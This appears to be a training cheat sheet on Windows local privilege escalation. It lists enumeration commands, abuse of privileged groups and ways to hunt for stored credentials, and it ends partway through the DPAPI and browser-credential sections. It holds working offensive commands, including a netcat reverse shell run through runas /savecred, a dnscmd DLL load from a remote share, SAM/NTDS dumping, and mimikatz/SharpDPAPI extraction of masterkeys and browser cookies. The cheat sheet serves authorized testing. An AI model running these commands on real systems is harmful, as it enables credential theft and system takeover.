# 🪟 Windows Local Privilege Escalation – Notes

> 📝 A complete note on Windows Local Privilege Escalation: every technique comes with an explanation of the idea, the commands, and the tools (a GitHub badge above each tool).
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the code block and choose **Preview** to turn it into a drawing.

---

# 🧭 0. Methodology

```mermaid
flowchart TD
    A[Shell as a low-priv user] --> B[Enumeration: whoami /all + systeminfo]
    B --> C{Got a dangerous privilege?<br/>SeImpersonate / SeBackup / SeDebug ...}
    C -- Yes --> P[Token Privilege Abuse<br/>Potatoes / reg save ...]
    C -- No --> D{Stored credentials?<br/>History / Unattend / Vault / DPAPI}
    D -- Yes --> R[runas / log in with the creds]
    D -- No --> E{Misconfiguration?<br/>Services / Tasks / Registry / DLL}
    E -- Yes --> S[Service / Task / DLL Hijack]
    E -- No --> F{Missing patches?}
    F -- Yes --> K[Kernel / Known CVE Exploit]
    P --> Z[NT AUTHORITY\SYSTEM]
    R --> Z
    S --> Z
    K --> Z
```

📌 **Explanation:** This order goes from the fastest and safest to the riskiest: first check your privileges, then look for stored passwords, then misconfigurations, and kernel exploits last (they can crash the machine with a BSOD).

![The four places to look for privesc](../images/diag-lpe-methodology.png)
*From an ordinary shell (`whoami /all`, `systeminfo`, and winPEAS / PrivescCheck), look in 4 places in order: **Credentials** → **Token privileges** → **Misconfigurations** (services, registry, tasks and DLLs) → **Missing patches** as the last resort.*

## 📖 Quick theory you need to understand

### Access Tokens

Every process or thread runs with an **Access Token** containing: the user's SID, the group SIDs, the **Privileges**, and the **Integrity Level**. Windows compares this token with any object's ACL to decide whether you can access it.
- **Primary Token:** attached to a process.
- **Impersonation Token:** a thread temporarily takes another user's identity (like a server serving a client). This is the basis of the Potatoes and SeImpersonate.

### ACLs (DACL / SACL / ACE)

Every object (file, service, registry key, process) has a **Security Descriptor** containing:
- **DACL:** a list of **ACEs** saying who is allowed / denied what. If there is no DACL at all = anyone can do anything.
- **SACL:** defines what gets recorded in the audit logs.
- **Owner:** the object's owner can always change the DACL.

### Integrity Levels

| Level | Who |
|---|---|
| **System** | Services and the kernel (`NT AUTHORITY\SYSTEM`) |
| **High** | An admin after passing UAC ("Run as administrator") |
| **Medium** | Ordinary users + an admin before UAC (the default) |
| **Low** | Sandboxes (such as browser tabs) |
| **Untrusted** | anonymous |

📌 **Explanation:** A process with a lower integrity level **cannot write** to an object with a higher one even if the DACL allows it (Mandatory Integrity Control). That is why an admin at Medium needs a UAC bypass to reach High.

---

# 1️⃣ Basic Enumeration

## System

```powershell
systeminfo                                   # version, build, architecture, hotfixes
[Environment]::Is64BitOperatingSystem        # 64-bit or not
Get-HotFix | sort InstalledOn                # installed patches
wmic qfe get Caption,Description,HotFixID,InstalledOn
hostname
```

📌 **Explanation:** `systeminfo` is the most important command: it tells you the Windows version, the build and the patches, and from that you know whether a kernel exploit is possible. The architecture matters for choosing the right version of a tool (x86 / x64).

## Current user

```powershell
whoami
whoami /all          # user + groups + privileges + Integrity Level
```

📌 **Explanation:** `whoami /all` combines `/user`, `/groups` and `/priv` in one command. Watch the **Mandatory Label** line: if it is `Medium` and you are in the Administrators group → UAC is on and you need a UAC bypass.

## Environment and executables

```powershell
set                       # all environment variables (cmd)
Get-ChildItem Env:        # the same thing in PowerShell
echo %PATH%               # the value of a specific variable
where <EXE NAME>          # the location of an executable
help dir                  # a command's documentation
```

📌 **Explanation:** `PATH` matters for **DLL Hijacking**: if the PATH contains a folder you can write to, you may be able to put a malicious DLL in it.

## Network

```powershell
ipconfig /all
route print
arp -a
netstat -ano                       # open ports + the PID
netsh advfirewall show allprofiles
```

📌 **Explanation:** `netstat -ano` reveals services running only on `127.0.0.1` (not visible from outside). One of them may be a weak service running as SYSTEM that you can port forward and exploit.

## Protection

```powershell
Get-MpComputerStatus | select AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
$ExecutionContext.SessionState.LanguageMode        # FullLanguage or ConstrainedLanguage
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled   # LAPS
```

📌 **Explanation:** Before uploading tools, know what you will face: is Defender running? Does AppLocker block executables from certain folders? Is PowerShell in **Constrained Language Mode** (you will not be able to use .NET and large scripts)? Is LAPS in use (a different Local Admin password on every machine)?

## Credential protection and logging settings

```powershell
# WDigest – if 1, passwords are stored in clear text in LSASS
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential

# LSA Protection – if 1 or 2, LSASS runs as PPL (mimikatz cannot easily read it)
reg query HKLM\SYSTEM\CurrentControlSet\Control\LSA /v RunAsPPL

# Credential Guard – if 1 or 2, secrets are isolated in VBS
reg query HKLM\SYSTEM\CurrentControlSet\Control\LSA /v LsaCfgFlags

# Cached Domain Credentials – the number of stored logons (DCC2 hashes)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v CachedLogonsCount

# Auditing and Event Forwarding
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager

# PowerShell Logging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription     # OutputDirectory = where the transcripts are
```

📌 **Explanation:**
- **WDigest = 1** → once you are SYSTEM, `sekurlsa::logonpasswords` will return the passwords in **clear text**.
- **RunAsPPL / Credential Guard** → pulling credentials from LSASS will be much harder, so focus on other routes (SAM, DPAPI).
- **CachedLogonsCount** → the number of domain users whose hash (DCC2 – hashcat `2100`) is stored on the machine so they can log in without a DC.
- **WEF** → logs are sent to a central server, so whatever you do will be seen even if you clear the local logs.
- **Transcription / ScriptBlockLogging** → every PowerShell command is recorded. On the other hand, old transcript files may contain admin passwords.

## Drives and proxy

```powershell
Get-PSDrive -PSProvider FileSystem                                 # all drives (is there a D: or a network drive?)
wmic logicaldisk get caption,description,providername
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" | findstr /i "Proxy"
```

📌 **Explanation:** Other drives or connected network shares often contain backups and configuration files. The proxy settings matter for knowing how a reverse shell will get out.

> 🧪 **Worked example:** a webshell on `WEB01`: `whoami /all` → `iis apppool\defaultapppool` and **SeImpersonatePrivilege = Enabled** → `systeminfo` → Windows Server 2019 x64 → `netstat -ano` → SQL on `127.0.0.1:1433`. The fastest route here is section 6️⃣ (Potato), before anything else.

---

# 2️⃣ Users, Groups & Permissions

![Groups one step away from admin](../images/diag-lpe-groups.png)
*Groups that are not "Administrators" but lead to it: **Backup Operators** (SAM / NTDS), **Server Operators** (services), **DnsAdmins** (a DLL in `dns.exe`), **Print Operators** (drivers), **Event Log Readers** (passwords in the logs), **Hyper-V Admins**, **Account Operators**.*

```powershell
whoami /groups                       # my groups
whoami /priv                         # my privileges
net accounts                         # the password / lockout policy
net user                             # local users
net user <USERNAME>                  # a user's details
Get-LocalUser                        # local users (PowerShell)
Get-LocalGroup                       # local groups
Get-LocalGroupMember Administrators  # Members of a group
wmic useraccount get domain,name,sid # users and SIDs
qwinsta                              # open sessions on the machine
```

📌 **Explanation:** You learn who the admins are and who is logged in right now (`qwinsta`). If an admin is logged in and you become SYSTEM, you can pull their credentials from memory.

```powershell
Get-ChildItem C:\Users -Force                 # home folders (can you enter another user's folder?)
Get-Clipboard                                 # clipboard contents (sometimes a password that was just copied)
```

## Privileged groups

If your user is in one of these groups, you probably have a direct route to SYSTEM or admin:

| Group | Why it is dangerous | Exploitation |
|---|---|---|
| **Administrators** | Local admin | UAC bypass → High → SYSTEM (the "From Admin / High to SYSTEM" section) |
| **Backup Operators** | They hold SeBackup and SeRestore | Pull SAM / SYSTEM / NTDS.dit (section 6) |
| **Server Operators** | They can modify and start services (on the DC) | `sc config <svc> binPath=` → SYSTEM |
| **Print Operators** | They hold SeLoadDriverPrivilege | Load a vulnerable driver |
| **DnsAdmins** | They can choose a DLL that the DNS service loads (SYSTEM on the DC) | `dnscmd <DC> /config /serverlevelplugindll \\<IP>\share\evil.dll`, then restart DNS |
| **Event Log Readers** | They read the Security log | Look for commands containing passwords (Event 4688 if command line auditing is on) |
| **Hyper-V Administrators** | Full control of the VMs | If there is a virtualized DC → take its disk |
| **Account Operators** | They modify unprotected users and groups | Change a password / add to a group |
| **Remote Management Users** | WinRM | Access (not direct privesc) |

```powershell
# Event Log Readers – look for command lines containing passwords
wevtutil qe Security /rd:true /f:text /q:"*[System[(EventID=4688)]]" | findstr /i "/user /pass password"
```

📌 **Explanation:** It reads process creation events (4688) from the Security log and searches them for words like `/user` and `password`. Admins sometimes run commands such as `net use \\server /user:admin P@ss`.

## File permissions (icacls)

```powershell
icacls <FILE>
icacls "C:\Program Files\MyApp\service.exe"
```

📌 **Explanation:** It shows who has rights on the file. The codes:

| Symbol | Meaning |
|---|---|
| `F` | Full Control |
| `M` | Modify (change + delete) |
| `W` | Write |
| `RX` | Read & Execute |
| `R` | Read |
| `(I)` | The right is inherited from the parent folder |
| `(OI)` / `(CI)` | Inherited by the files / folders inside |

🎯 **What you are looking for:** `BUILTIN\Users`, `Everyone`, `Authenticated Users` or your own user with `F`, `M` or `W` on a file that runs as SYSTEM.

## accesschk (Sysinternals)

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20AccessChk-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)

```powershell
.\accesschk.exe /accepteula -uwcqv "Authenticated Users" *     # services any user can modify
.\accesschk.exe /accepteula -uwdq "C:\Program Files\"          # writable folders
.\accesschk.exe /accepteula -kvuqsw hklm\System\CurrentControlSet\services   # writable service registry keys
```

📌 **Explanation:** A Microsoft tool that shows the effective permissions on services, files and the registry. The flags: `-u` hides errors, `-w` shows only what has write access, `-c` services, `-k` registry, `-d` folders, `-q` no banner, `-v` details, `-s` recursive.

> 🧪 **Worked example:** `whoami /groups` → `BUILTIN\Backup Operators` → from an elevated shell: `reg save HKLM\SAM C:\Temp\sam` and `reg save HKLM\SYSTEM C:\Temp\system` → `secretsdump.py -sam sam -system system LOCAL` → the local Administrator's hash → PtH. If the machine is a **DC**: `diskshadow` + `robocopy /b` for `ntds.dit` → every hash in the domain.

---

# 3️⃣ Hunting for Credentials (stored passwords)

## Searching files

```powershell
Get-ChildItem -Path C:\Users\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\Users\ -Include *.txt,*.ini,*.config,*.xml,*.ps1 -File -Recurse -ErrorAction SilentlyContinue
findstr /SIM /C:"password" *.txt *.ini *.config *.xml
```

📌 **Explanation:** It looks for KeePass files (`.kdbx`), text files and configuration files that may contain passwords. `findstr /SIM` searches for the word password inside files (`S` recursive, `I` case-insensitive, `M` prints only the file name).

## PowerShell history and transcripts

```powershell
Get-History                                              # the current session's history only
(Get-PSReadlineOption).HistorySavePath                   # the location of the history file
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt   # all users (needs permission)
```

📌 **Explanation:** `Get-History` shows only the current session's commands, but **PSReadLine** saves every command ever typed to a permanent file. Many admins type passwords in commands such as `ConvertTo-SecureString` or `net user`.

```powershell
Start-Transcript -Path "C:\Users\Public\Log.txt"
Stop-Transcript
```

📌 **Explanation:** A transcript records everything in the session (commands + output) in a file. If the admin enabled it through a GPO, look for old transcript files (usually in `Documents` or a folder defined in the policy).

## Installation files (Unattend / Sysprep)

```powershell
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\Windows\System32\Sysprep\sysprep.xml
type C:\Windows\System32\Sysprep\Unattend.xml
```

📌 **Explanation:** The Administrator password is sometimes left behind in automatic installation files (sometimes only in Base64; decode it with `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('<b64>'))`).

## Registry

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword AutoAdminLogon"
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s | findstr /i "HostName UserName ProxyPassword"
reg query HKLM /f password /t REG_SZ /s
```

📌 **Explanation:**
- **Winlogon**: if AutoLogon is enabled, the password may be stored in clear text in `DefaultPassword`.
- **PuTTY**: saved sessions may contain proxy passwords.
- The last command searches all of HKLM for the word password (slow, with many results).

## Wi-Fi

```powershell
netsh wlan show profiles
netsh wlan show profile name="<SSID>" key=clear
```

📌 **Explanation:** It shows stored Wi-Fi passwords (the `Key Content` line). You usually need admin to see the key.

## IIS / Web Configs

```powershell
type C:\inetpub\wwwroot\web.config
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
Get-ChildItem C:\inetpub -Include web.config,appsettings.json -Recurse -ErrorAction SilentlyContinue
```

📌 **Explanation:** Website configuration files usually contain database **connection strings** with passwords, and sometimes the same password belongs to an admin.

```powershell
C:\Windows\System32\inetsrv\appcmd.exe list apppool /text:*      # App Pool passwords (processModel.password)
C:\Windows\System32\inetsrv\appcmd.exe list vdir /text:*         # Virtual Directory passwords
```

📌 **Explanation:** If IIS is installed and `appcmd` works for you, it returns the credentials of the accounts the App Pools run as, in **clear text** (usually needs admin, but try it).

## Saved PowerShell Credentials (Export-Clixml)

```powershell
Get-ChildItem C:\ -Include *.xml,*.cred -Recurse -ErrorAction SilentlyContinue | Select-String "System.Management.Automation.PSCredential" -List
$cred = Import-Clixml -Path C:\Scripts\creds.xml
$cred.GetNetworkCredential().Password
```

📌 **Explanation:** Many scripts save credentials with `Export-Clixml` (encrypted with the DPAPI of the user who created them). If you are the same user (or have their master key), `Import-Clixml` decrypts them and you get the password in clear text.

## RDP

```powershell
reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s          # servers connected to over RDP + the user
Get-ChildItem C:\Users\*\Documents\*.rdp -ErrorAction SilentlyContinue
type "$env:LOCALAPPDATA\Microsoft\Remote Desktop Connection Manager\RDCMan.settings"
```

📌 **Explanation:** It shows the machines the user connected to over RDP and the user name used. **RDCMan** (an RDP management tool) saves `.rdg` files containing passwords encrypted with DPAPI → `SharpDPAPI.exe rdg`.

## Recently run commands (RunMRU)

```powershell
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

📌 **Explanation:** Everything the user typed in the **Run** window (`Win + R`). It sometimes contains commands with credentials or share paths.

## Sticky Notes

```powershell
type "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite"
```

📌 **Explanation:** People write passwords in Sticky Notes. The file is a SQLite database: open it with `sqlite3` or search inside it with `findstr`.

## SAM & SYSTEM Backups

```powershell
dir C:\Windows\repair\SAM, C:\Windows\repair\SYSTEM -ErrorAction SilentlyContinue
dir C:\Windows\System32\config\RegBack\ -ErrorAction SilentlyContinue
```

📌 **Explanation:** Old backups of SAM and SYSTEM. If you can read them → `secretsdump` (as with SeBackup) and you get the local users' hashes.

## GPP Passwords (Group Policy Preferences)

```powershell
Get-ChildItem "C:\ProgramData\Microsoft\Group Policy\History" -Include Groups.xml,Services.xml,ScheduledTasks.xml,DataSources.xml,Drives.xml -Recurse -ErrorAction SilentlyContinue | Select-String cpassword
findstr /S /I cpassword \\<DOMAIN>\SYSVOL\<DOMAIN>\Policies\*.xml
```

```bash
gpp-decrypt "<cpassword>"
```

📌 **Explanation:** It used to be possible to set passwords (Local Admin, services, tasks) in a GPO through **Group Policy Preferences**, and they were stored in XML encrypted with AES **using a key Microsoft published**. Any `cpassword` you find (in SYSVOL or the machine's cached copy) is decrypted immediately with `gpp-decrypt`.

## Cloud Credentials

```powershell
type $env:USERPROFILE\.aws\credentials
dir $env:USERPROFILE\.azure\                            # msal_token_cache / accessTokens.json
dir $env:APPDATA\gcloud\                                # credentials.db / access_tokens.db
```

📌 **Explanation:** The AWS, Azure and GCP CLIs store keys and tokens in files in the user's folder, which may give you access to an entire cloud.

## SSH Keys

```powershell
dir $env:USERPROFILE\.ssh\
reg query HKCU\Software\OpenSSH\Agent\Keys
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys
```

📌 **Explanation:** Private keys in `.ssh`. The Windows **ssh-agent** stores the keys added to it in the registry encrypted with DPAPI (you can decrypt them if you are the same user).

## OpenVPN / Wi-Fi / Browsers

```powershell
reg query HKCU\Software\OpenVPN-GUI\configs /s          # passwords encrypted with DPAPI
dir "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
dir "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data"
dir "$env:APPDATA\Mozilla\Firefox\Profiles\"
```

📌 **Explanation:** Browsers store saved passwords in encrypted SQLite databases. Full details and tools are in the **Browser Credentials Extraction** section below.

## Recycle Bin

```powershell
Get-ChildItem -Force -Recurse 'C:\$Recycle.Bin' -ErrorAction SilentlyContinue
(New-Object -ComObject Shell.Application).Namespace(10).Items() | select Name,Path
```

📌 **Explanation:** Files that were deleted but are still in the Recycle Bin, sometimes configuration files or backups containing passwords.

## Alternate Data Streams (ADS)

```powershell
dir /r C:\Users\<USER>\Desktop
Get-Item C:\path\file.txt -Stream *
Get-Content C:\path\file.txt -Stream secret
```

📌 **Explanation:** NTFS lets any file have hidden "streams" alongside its main content (`file.txt:secret`). Plain `dir` does not show them; `dir /r` does. They appear often in CTFs.

## Leaked credentials in Git repos

```powershell
Get-ChildItem C:\ -Directory -Filter .git -Recurse -Force -ErrorAction SilentlyContinue
cd C:\Projects\App
git log --oneline
git log -p | Select-String -Pattern "password|secret|token|apikey" -Context 2
git show <COMMIT>
```

📌 **Explanation:** Developers sometimes push a password in a commit and delete it in a later one, but the password **is still in the history**. `git log -p` shows every change in every commit.

## Hardcoded Credentials (Decompiling)

[![GitHub](https://img.shields.io/badge/GitHub-dnSpyEx%2FdnSpy-181717?logo=github)](https://github.com/dnSpyEx/dnSpy)
[![GitHub](https://img.shields.io/badge/GitHub-java--decompiler%2Fjd--gui-181717?logo=github)](https://github.com/java-decompiler/jd-gui)

```powershell
Get-ChildItem C:\ -Include *.exe,*.dll,*.jar,*.config -Recurse -ErrorAction SilentlyContinue | ?{ $_.FullName -notmatch 'Windows|Program Files' }
```

📌 **Explanation:** Custom programs (especially **.NET** and **Java**) often have passwords written into the code (connection strings, API keys). .NET and Java can be decompiled into readable code almost identical to the original:
- **dnSpy** for .NET files (`.exe` / `.dll`): open the file and search for `password` or `connectionString`.
- **JD-GUI** for Java files (`.jar` / `.class`).

## Credentials in process memory

[![Docs](https://img.shields.io/badge/Microsoft-Sysinternals%20ProcDump-0078D4?logo=microsoft)](https://learn.microsoft.com/en-us/sysinternals/downloads/procdump)

```powershell
.\procdump64.exe -accepteula -ma <PID> C:\Users\Public\app.dmp
strings64.exe C:\Users\Public\app.dmp | findstr /i "password"
```

📌 **Explanation:** Programs such as FTP clients or administration tools keep the password in memory while they run. If the process is yours (the same user), dump it and search inside.

## Monitoring command lines

```powershell
$old = Get-CimInstance Win32_Process | select -ExpandProperty CommandLine
while ($true) {
  $p = Get-CimInstance Win32_Process | select -ExpandProperty CommandLine
  Compare-Object -ReferenceObject $old -DifferenceObject $p | ?{ $_.SideIndicator -eq '=>' } | select -ExpandProperty InputObject
  $old = $p; Start-Sleep 1
}
```

📌 **Explanation:** It checks for new processes every second and prints their command lines. If a task or script runs something with a password in the arguments (`net use ... /user:admin Pass`), you will catch it.

## SCCM Network Access Account

[![GitHub](https://img.shields.io/badge/GitHub-Mayyhem%2FSharpSCCM-181717?logo=github)](https://github.com/Mayyhem/SharpSCCM)

```powershell
.\SharpSCCM.exe local secrets -m wmi       # needs local admin
```

📌 **Explanation:** Machines with the SCCM client store a **Network Access Account** (a domain account) encrypted with the machine's DPAPI in WMI. This account often has broader rights than it should.

## Tools that look for passwords automatically

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FLaZagne-181717?logo=github)](https://github.com/AlessandroZ/LaZagne)
[![GitHub](https://img.shields.io/badge/GitHub-Arvanaghi%2FSessionGopher-181717?logo=github)](https://github.com/Arvanaghi/SessionGopher)
[![GitHub](https://img.shields.io/badge/GitHub-SnaffCon%2FSnaffler-181717?logo=github)](https://github.com/SnaffCon/Snaffler)

```powershell
.\LaZagne.exe all                                   # browsers, Wi-Fi, mail, DBs, sysadmin tools ...
. .\SessionGopher.ps1; Invoke-SessionGopher -Thorough   # PuTTY / WinSCP / RDP / FileZilla sessions
.\Snaffler.exe -s -o snaffler.log                   # sensitive files in shares
```

📌 **Explanation:**
- **LaZagne:** extracts saved passwords from dozens of programs at once.
- **SessionGopher:** specializes in saved sessions of remote access tools.
- **Snaffler:** goes over the shares looking for files likely to contain credentials (config, keys, scripts).

> 🧪 **Worked example:** `type (Get-PSReadlineOption).HistorySavePath` → a line containing `ConvertTo-SecureString '<password>' -AsPlainText -Force` for the user `svc_backup` → `runas /user:corp\svc_backup cmd` → `svc_backup` is admin on the machine. Or `C:\Windows\Panther\Unattend.xml` contains `<AdministratorPassword>` in base64 → local admin.

---

# 4️⃣ Credential Manager & Windows Vault

![Credential Manager and DPAPI](../images/diag-lpe-credman.png)
*(1) `cmdkey /list` shows you what is stored without the secret → (2) each blob is encrypted with a specific masterkey → (3) the masterkey is decrypted with the user's password / the NT hash / `/rpc` to the DC / the domain backup key → (4) SharpDPAPI or `dpapi::cred` → plaintext.*

```powershell
cmdkey /list                                              # stored credentials
cmdkey /add:MyServer /user:MyUser /pass:MyPassword        # add
cmdkey /delete:MyServer                                   # delete
vaultcmd /list                                            # the vaults
vaultcmd /listcreds:"Web Credentials" /all                # a vault's contents
vaultcmd /listcreds:"Windows Credentials" /all
```

📌 **Explanation:** **Credential Manager** is where Windows saves passwords (RDP, network shares, websites). `cmdkey /list` shows only the credential **names**, not the passwords, but that is enough for exploitation:

```powershell
runas /savecred /user:<DOMAIN\Administrator> "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe"
```

📌 **Explanation:** If `cmdkey /list` contains an admin's credential, `runas /savecred` uses it without you knowing the password and runs the command with that admin's rights.

```text
mimikatz # vault::list
mimikatz # vault::cred /patch
```

📌 **Explanation:** To view the vault's contents (including passwords): the contents are encrypted with **DPAPI** (the next section).

> 🧪 **Worked example:** `cmdkey /list` → `Target: Domain:interactive=WS01\Administrator` (saved earlier with `runas /savecred`) → `runas /savecred /user:WS01\Administrator "cmd.exe /c <command>"` → the command ran as admin **without us knowing the password**. If you want the password itself: `SharpDPAPI.exe credentials /rpc` from the user's session.

---

# 5️⃣ DPAPI (Data Protection API)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)
[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

**DPAPI** is a Windows component used by any program that wants to store sensitive data encrypted (Chrome, Edge, Outlook, Credential Manager, Wi-Fi, certificates, RDP passwords). The data is encrypted with keys tied to the user's password, so if you get the key you can decrypt **everything**.

```mermaid
flowchart TD
    PW[User password / NTLM hash] --> PK[Pre-Key - SHA1]
    PK --> MK[Master Key<br/>Protect\SID\GUID]
    DBK[Domain Backup Key<br/>on the DC - never changes] -. backup copy .-> MK
    MK --> BLOB[DPAPI Blob<br/>Credentials / Vault / Chrome ...]
    BLOB --> SECRET[The password / the data]
```

📌 **Explanation of the diagram:**
1. A **Pre-Key** (SHA1) is made from the user's password (or the NTLM hash for a domain user).
2. The Pre-Key encrypts the **Master Keys**. Each Master Key has a GUID and is stored in `Protect\{SID}\`.
3. The Master Key encrypts the actual data (**Blobs**). Every blob starts with `01 00 00 00`, and its header contains the GUID of the Master Key that encrypted it.
4. In a domain, every Master Key has a copy encrypted with the **Domain Backup Key** stored on the DC. That key **never changes** → whoever reaches the DC can decrypt the Master Keys of every user in the domain.

🎯 **Why does this matter?** If you have the user's password or hash you can:
- Decrypt any of their DPAPI data **offline** without calling any API.
- Crack the password offline by trying to generate a correct DPAPI key.

## File locations

```powershell
# Master Keys
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Local\Microsoft\Protect\

# encrypted blobs (Credential Manager / Vault)
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Vault\
dir /a:h C:\Users\<USER>\AppData\Local\Microsoft\Credentials\
```

📌 **Explanation:** These files are **hidden**, so you need `-Hidden` or `/a:h`. Try both `Roaming` and `Local`. `<SID>` is the user's Security Identifier.

## Ways to extract the Master Keys

| What you have | The method |
|---|---|
| **Domain Admin** | Pull the Domain Backup Key → decrypt every user's Master Keys |
| **Local Admin** | Read LSASS memory → the Master Keys of logged-in users |
| **Local Admin** | Read the LSA Secret `DPAPI_SYSTEM` → the machine's Master Keys (SYSTEM) |
| **The user's password / hash** | Decrypt their Master Keys directly |
| **A session as the user** | Ask the DC to decrypt the Master Key over RPC (MS-BKRP) |

```text
# 1) Domain Admin – Domain Backup Key
mimikatz # lsadump::backupkeys /system:<DC> /export
SharpDPAPI.exe backupkey /server:<DC.domain.local> /file:key.pvk

# 2) Local Admin – from LSASS memory
mimikatz # privilege::debug
mimikatz # sekurlsa::dpapi

# 3) Local Admin – DPAPI_SYSTEM (machine master keys)
mimikatz # lsadump::secrets /system:DPAPI_SYSTEM /export

# 4) you have the password
mimikatz # dpapi::masterkey /in:"C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /sid:<USER_SID> /password:<PASSWORD> /protected
SharpDPAPI.exe masterkeys /password:<PASSWORD>

# 5) inside the user's session – ask the DC
mimikatz # dpapi::masterkey /in:"C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /rpc
SharpDPAPI.exe masterkeys /rpc
```

📌 **Explanation:** Each method gives you Master Keys (GUID → SHA1). Then you decrypt the blobs:

```text
mimikatz # dpapi::cred /in:C:\Users\<USER>\AppData\Roaming\Microsoft\Credentials\<FILE> /masterkey:<SHA1>
SharpDPAPI.exe credentials /pvk:key.pvk           # with the Domain Backup Key
SharpDPAPI.exe triage /password:<PASSWORD>        # everything at once (credentials + vaults + certs)
SharpChrome.exe logins /pvk:key.pvk               # Chrome / Edge passwords
```

## Finding DPAPI blobs anywhere

```powershell
SharpDPAPI.exe search /type:registry                         # the whole registry (or /path:HKLM)
SharpDPAPI.exe search /type:folder /path:C:\Users\<USER>\AppData\
SharpDPAPI.exe search /type:file /path:C:\path\to\file
SharpDPAPI.exe search /type:base64 /base:<base64 string>
```

📌 **Explanation:** It looks for the bytes `01 00 00 00 D0 8C 9D DF ...` (the DPAPI blob header) in the registry, files or Base64 text. Many programs store DPAPI-encrypted data in little-known places.

## SharpDPAPI – from the user's context vs from another context

```powershell
# from the context of the user who saved the credentials: the API decrypts directly
SharpDPAPI.exe <command> /unprotect

# from another context (admin): you need the user's masterkey
SharpDPAPI.exe <command>                       # gives you the GUID of the required masterkey
SharpDPAPI.exe <command> {guid}:sha1_masterkey # the sha1 from the LSASS dump (even with Credential Guard)
```

📌 **Explanation:** `/unprotect` uses `CryptUnprotectData()`, which only works if you are **the same user**. If you are only admin on the machine, you must get the user's **masterkey** from LSASS memory (for example with pypykatz on a dump) and give it to the tool in the form `{guid}:sha1`.

---

# 🌐 Browser Credentials Extraction

Browsers are among the richest places for credentials: saved passwords, cookies (which may get you past MFA), tokens and history. This section explains how that data is stored and how to extract it.

## File locations

| Browser | Folder | Important files |
|---|---|---|
| **Chrome** | `%LOCALAPPDATA%\Google\Chrome\User Data\` | `Local State`, `Default\Login Data`, `Default\Network\Cookies`, `Default\Web Data`, `Default\History` |
| **Edge** | `%LOCALAPPDATA%\Microsoft\Edge\User Data\` | The same files as Chrome (Chromium) |
| **Brave** | `%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\` | The same files as Chrome (Chromium) |
| **Opera** | `%APPDATA%\Opera Software\Opera Stable\` | The same files as Chrome (Chromium) |
| **Firefox** | `%APPDATA%\Mozilla\Firefox\Profiles\<profile>\` | `logins.json`, `key4.db`, `cookies.sqlite`, `places.sqlite` |

📌 **Explanation:**
- `Login Data`: a SQLite database with the saved passwords (encrypted).
- `Cookies`: the session cookies (encrypted). If you steal them, you can enter the account without a password or MFA until the session expires.
- `Web Data`: the autofill data (addresses, cards).
- `Local State`: a JSON file containing **the key** that decrypts all of the above.
- If there is more than one profile, you will find `Profile 1` and `Profile 2` folders next to `Default`.

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data" -Directory -ErrorAction SilentlyContinue | ?{ $_.Name -match '^(Default|Profile \d+)$' } | select FullName
Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -ErrorAction SilentlyContinue
```

## How Chrome encrypts (Chromium)

```mermaid
flowchart TD
    DP[User DPAPI] --> K10["Local State → os_crypt.encrypted_key<br/>(AES key encrypted with DPAPI)"]
    K10 --> V10["v10 / v11 blobs<br/>AES-256-GCM"]
